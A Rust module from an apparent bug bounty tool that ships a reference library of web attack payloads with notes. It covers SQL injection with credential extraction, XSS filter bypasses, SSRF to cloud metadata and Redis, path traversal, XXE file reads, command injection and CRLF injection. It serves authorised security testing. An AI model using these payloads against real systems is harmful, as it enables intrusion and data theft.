//! Built-in payload library for common web bug classes.
//!
//! This module is reference data only: reconledger never sends a request.
//! Copy a payload into Burp, curl or your own tool and test only targets that
//! are in scope for the program you work on.

pub mod checklist;

use clap::ValueEnum;

/// Experience level a payload or checklist item is written for.
#[derive(Debug, Clone, Copy, PartialEq, Eq, ValueEnum)]
pub enum Level {
    /// First weeks of hunting.
    Basic,
    /// Comfortable with Burp and manual testing.
    Intermediate,
    /// Deep testing, filter bypasses and edge cases.
    Advanced,
}

impl Level {
    /// Every level, easiest first.
    pub const ALL: [Level; 3] = [Level::Basic, Level::Intermediate, Level::Advanced];

    /// Lower case label used on the command line.
    pub fn label(self) -> &'static str {
        match self {
            Level::Basic => "basic",
            Level::Intermediate => "intermediate",
            Level::Advanced => "advanced",
        }
    }
}

impl std::fmt::Display for Level {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(self.label())
    }
}

/// A bug class with its own payload set.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Class {
    /// SQL injection.
    Sqli,
    /// Cross site scripting.
    Xss,
    /// Server side request forgery.
    Ssrf,
    /// Open redirect.
    OpenRedirect,
    /// Local file inclusion and path traversal.
    Lfi,
    /// Server side template injection.
    Ssti,
    /// XML external entity.
    Xxe,
    /// Command injection.
    CmdInjection,
    /// CRLF and header injection.
    Crlf,
}

impl Class {
    /// Every class, in display order.
    pub const ALL: [Class; 9] = [
        Class::Sqli,
        Class::Xss,
        Class::Ssrf,
        Class::OpenRedirect,
        Class::Lfi,
        Class::Ssti,
        Class::Xxe,
        Class::CmdInjection,
        Class::Crlf,
    ];

    /// Short name used with `--class`.
    pub fn slug(self) -> &'static str {
        match self {
            Class::Sqli => "sqli",
            Class::Xss => "xss",
            Class::Ssrf => "ssrf",
            Class::OpenRedirect => "open-redirect",
            Class::Lfi => "lfi",
            Class::Ssti => "ssti",
            Class::Xxe => "xxe",
            Class::CmdInjection => "cmd-injection",
            Class::Crlf => "crlf",
        }
    }

    /// Human readable name.
    pub fn label(self) -> &'static str {
        match self {
            Class::Sqli => "SQL injection",
            Class::Xss => "Cross site scripting",
            Class::Ssrf => "Server side request forgery",
            Class::OpenRedirect => "Open redirect",
            Class::Lfi => "Local file inclusion",
            Class::Ssti => "Server side template injection",
            Class::Xxe => "XML external entity",
            Class::CmdInjection => "Command injection",
            Class::Crlf => "CRLF injection",
        }
    }

    /// Parse the `--class` value, accepting the slug and a few aliases.
    pub fn parse(input: &str) -> Option<Class> {
        let key = input.trim().to_lowercase().replace('_', "-");
        Class::ALL.into_iter().find(|class| {
            class.slug() == key
                || match class {
                    Class::Sqli => key == "sql",
                    Class::Xss => key == "cross-site-scripting",
                    Class::Ssrf => key == "ssrf",
                    Class::OpenRedirect => key == "redirect",
                    Class::Lfi => key == "path-traversal" || key == "lfi",
                    Class::Ssti => key == "template",
                    Class::Xxe => key == "xxe",
                    Class::CmdInjection => key == "rce" || key == "command",
                    Class::Crlf => key == "header-injection",
                }
        })
    }
}

/// One payload with a short explanation.
#[derive(Debug, Clone, Copy)]
pub struct Payload {
    /// Bug class the payload belongs to.
    pub class: Class,
    /// Level it is written for.
    pub level: Level,
    /// The value to try.
    pub value: &'static str,
    /// What it does and where to use it.
    pub note: &'static str,
}

/// Every built-in payload.
pub fn all() -> &'static [Payload] {
    PAYLOADS
}

/// Filter payloads by class, level and a free text search.
pub fn filter(class: Option<Class>, level: Option<Level>, search: &str) -> Vec<&'static Payload> {
    let needle = search.to_lowercase();
    PAYLOADS
        .iter()
        .filter(|payload| class.map_or(true, |value| payload.class == value))
        .filter(|payload| level.map_or(true, |value| payload.level == value))
        .filter(|payload| {
            needle.is_empty()
                || payload.value.to_lowercase().contains(&needle)
                || payload.note.to_lowercase().contains(&needle)
        })
        .collect()
}

static PAYLOADS: &[Payload] = &[
    // SQL injection
    Payload {
        class: Class::Sqli,
        level: Level::Basic,
        value: "' OR '1'='1' -- ",
        note: "Login and search forms. True condition in a string context.",
    },
    Payload {
        class: Class::Sqli,
        level: Level::Basic,
        value: "'",
        note: "Single quote probe. A database error or a change in the page means the input reaches SQL.",
    },
    Payload {
        class: Class::Sqli,
        level: Level::Basic,
        value: "1' ORDER BY 1-- -",
        note: "Start column counting. Increase the number until the page errors.",
    },
    Payload {
        class: Class::Sqli,
        level: Level::Basic,
        value: "1 UNION SELECT NULL-- -",
        note: "Union probe. Add NULL values until the column count matches.",
    },
    Payload {
        class: Class::Sqli,
        level: Level::Intermediate,
        value: "1' AND (SELECT SLEEP(5))-- -",
        note: "MySQL time based blind test. A five second delay confirms injection.",
    },
    Payload {
        class: Class::Sqli,
        level: Level::Intermediate,
        value: "1'; WAITFOR DELAY '0:0:5'-- -",
        note: "MSSQL time based blind test.",
    },
    Payload {
        class: Class::Sqli,
        level: Level::Intermediate,
        value: "1' UNION SELECT username, password FROM users-- -",
        note: "Data extraction once the column count is known.",
    },
    Payload {
        class: Class::Sqli,
        level: Level::Advanced,
        value: "1' AND (SELECT 1 FROM (SELECT SLEEP(5))a)-- -",
        note: "Time based payload that survives some subquery filters.",
    },
    Payload {
        class: Class::Sqli,
        level: Level::Advanced,
        value: "1'/**/UNION/**/SELECT/**/NULL,NULL-- -",
        note: "Comment based keyword filter bypass. Swap the comment style per database.",
    },
    Payload {
        class: Class::Sqli,
        level: Level::Advanced,
        value: "' OR 1=1 LIMIT 1 OFFSET 0-- -",
        note: "Row by row extraction when only one row is rendered.",
    },
    // XSS
    Payload {
        class: Class::Xss,
        level: Level::Basic,
        value: "<script>alert(1)</script>",
        note: "Classic reflected test in a value that lands in HTML.",
    },
    Payload {
        class: Class::Xss,
        level: Level::Basic,
        value: "\"><script>alert(1)</script>",
        note: "Break out of a quoted attribute.",
    },
    Payload {
        class: Class::Xss,
        level: Level::Basic,
        value: "<img src=x onerror=alert(1)>",
        note: "Works when script tags are filtered but inline handlers are not.",
    },
    Payload {
        class: Class::Xss,
        level: Level::Intermediate,
        value: "<svg/onload=alert(1)>",
        note: "Short SVG handler, useful in a length limited field.",
    },
    Payload {
        class: Class::Xss,
        level: Level::Intermediate,
        value: "javascript:alert(document.domain)",
        note: "Test in href, src and redirect parameters.",
    },
    Payload {
        class: Class::Xss,
        level: Level::Advanced,
        value: "<a href=\"jav&#x09;ascript:alert(1)\">x</a>",
        note: "Tab encoded scheme, bypasses naive `javascript:` filters.",
    },
    Payload {
        class: Class::Xss,
        level: Level::Advanced,
        value: "{{constructor.constructor('alert(1)')()}}",
        note: "Client side template injection probe in Angular style apps.",
    },
    // SSRF
    Payload {
        class: Class::Ssrf,
        level: Level::Basic,
        value: "http://127.0.0.1:80/",
        note: "Loopback probe in a URL or image import parameter.",
    },
    Payload {
        class: Class::Ssrf,
        level: Level::Basic,
        value: "http://169.254.169.254/latest/meta-data/",
        note: "AWS instance metadata. A response body means SSRF.",
    },
    Payload {
        class: Class::Ssrf,
        level: Level::Intermediate,
        value: "http://[::1]/",
        note: "IPv6 loopback, often missed by blacklists.",
    },
    Payload {
        class: Class::Ssrf,
        level: Level::Intermediate,
        value: "http://127.0.0.1.nip.io/",
        note: "DNS name that resolves to loopback, bypasses literal IP filters.",
    },
    Payload {
        class: Class::Ssrf,
        level: Level::Advanced,
        value: "http://2130706433/",
        note: "Integer encoded 127.0.0.1.",
    },
    Payload {
        class: Class::Ssrf,
        level: Level::Advanced,
        value: "gopher://127.0.0.1:6379/_INFO",
        note: "Gopher to Redis. Only use when the program allows it.",
    },
    // Open redirect
    Payload {
        class: Class::OpenRedirect,
        level: Level::Basic,
        value: "https://evil.example",
        note: "Plain absolute URL in a redirect, next or return parameter.",
    },
    Payload {
        class: Class::OpenRedirect,
        level: Level::Basic,
        value: "//evil.example",
        note: "Protocol relative URL, bypasses checks for `http`.",
    },
    Payload {
        class: Class::OpenRedirect,
        level: Level::Intermediate,
        value: "https://target.example@evil.example",
        note: "Userinfo trick. Browsers go to evil.example.",
    },
    Payload {
        class: Class::OpenRedirect,
        level: Level::Advanced,
        value: "https:evil.example",
        note: "Scheme without slashes, accepted by some browsers.",
    },
    // LFI
    Payload {
        class: Class::Lfi,
        level: Level::Basic,
        value: "../../../../etc/passwd",
        note: "Classic traversal probe.",
    },
    Payload {
        class: Class::Lfi,
        level: Level::Basic,
        value: "/etc/passwd",
        note: "Absolute path probe.",
    },
    Payload {
        class: Class::Lfi,
        level: Level::Intermediate,
        value: "....//....//....//etc/passwd",
        note: "Bypasses a single pass `../` removal.",
    },
    Payload {
        class: Class::Lfi,
        level: Level::Intermediate,
        value: "php://filter/convert.base64-encode/resource=index.php",
        note: "PHP source disclosure without executing the file.",
    },
    Payload {
        class: Class::Lfi,
        level: Level::Advanced,
        value: "%2e%2e%2f%2e%2e%2fetc%2fpasswd",
        note: "URL encoded traversal for filters that decode late.",
    },
    // SSTI
    Payload {
        class: Class::Ssti,
        level: Level::Basic,
        value: "{{7*7}}",
        note: "Look for 49 in the response.",
    },
    Payload {
        class: Class::Ssti,
        level: Level::Basic,
        value: "${7*7}",
        note: "Java and JavaScript style expressions.",
    },
    Payload {
        class: Class::Ssti,
        level: Level::Intermediate,
        value: "<%= 7*7 %>",
        note: "ERB and Ruby style template probe.",
    },
    Payload {
        class: Class::Ssti,
        level: Level::Advanced,
        value: "{{7*'7'}}",
        note: "Distinguishes Twig (`7777777`) from Jinja (`49`).",
    },
    // XXE
    Payload {
        class: Class::Xxe,
        level: Level::Basic,
        value: "<!DOCTYPE x [<!ENTITY e SYSTEM \"file:///etc/passwd\">]><x>&e;</x>",
        note: "Classic file read in an XML body.",
    },
    Payload {
        class: Class::Xxe,
        level: Level::Intermediate,
        value: "<!DOCTYPE x [<!ENTITY % p SYSTEM \"http://127.0.0.1:8000/x.dtd\">%p;]>",
        note: "External DTD, use an out of band listener.",
    },
    Payload {
        class: Class::Xxe,
        level: Level::Advanced,
        value: "<!DOCTYPE x [<!ENTITY e SYSTEM \"php://filter/convert.base64-encode/resource=/etc/passwd\">]>",
        note: "PHP filter wrapper for XXE on PHP targets.",
    },
    // Command injection
    Payload {
        class: Class::CmdInjection,
        level: Level::Basic,
        value: "; id",
        note: "Command separator probe where input reaches a shell.",
    },
    Payload {
        class: Class::CmdInjection,
        level: Level::Basic,
        value: "| whoami",
        note: "Pipe probe.",
    },
    Payload {
        class: Class::CmdInjection,
        level: Level::Intermediate,
        value: "$(sleep 5)",
        note: "Command substitution with a time delay.",
    },
    Payload {
        class: Class::CmdInjection,
        level: Level::Advanced,
        value: "`/bin/sl''eep 5`",
        note: "Quote split bypass for a filter that blocks `sleep`.",
    },
    // CRLF
    Payload {
        class: Class::Crlf,
        level: Level::Basic,
        value: "%0d%0aSet-Cookie: pwned=1",
        note: "Header injection in a redirect or Location value.",
    },
    Payload {
        class: Class::Crlf,
        level: Level::Intermediate,
        value: "%0d%0a%0d%0a<script>alert(1)</script>",
        note: "Response splitting with a body.",
    },
    Payload {
        class: Class::Crlf,
        level: Level::Advanced,
        value: "%E5%98%8A%E5%98%8DSet-Cookie: pwned=1",
        note: "Unicode line separators for filters that block `%0d%0a`.",
    },
];

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn every_class_has_payloads() {
        for class in Class::ALL {
            let found = filter(Some(class), None, "");
            assert!(!found.is_empty(), "{} has no payloads", class.slug());
            assert!(found.iter().all(|payload| payload.class == class));
        }
    }

    #[test]
    fn filters_by_level_and_search() {
        let basics = filter(Some(Class::Sqli), Some(Level::Basic), "");
        assert!(basics.iter().all(|payload| payload.level == Level::Basic));
        let found = filter(None, None, "sleep");
        assert!(found.len() >= 2);
        assert!(filter(None, None, "no-such-payload-xyz").is_empty());
    }

    #[test]
    fn parses_class_slugs_and_aliases() {
        assert_eq!(Class::parse("sqli"), Some(Class::Sqli));
        assert_eq!(Class::parse("SQL"), Some(Class::Sqli));
        assert_eq!(Class::parse("rce"), Some(Class::CmdInjection));
        assert_eq!(Class::parse("open_redirect"), Some(Class::OpenRedirect));
        assert_eq!(Class::parse("nope"), None);
    }
}
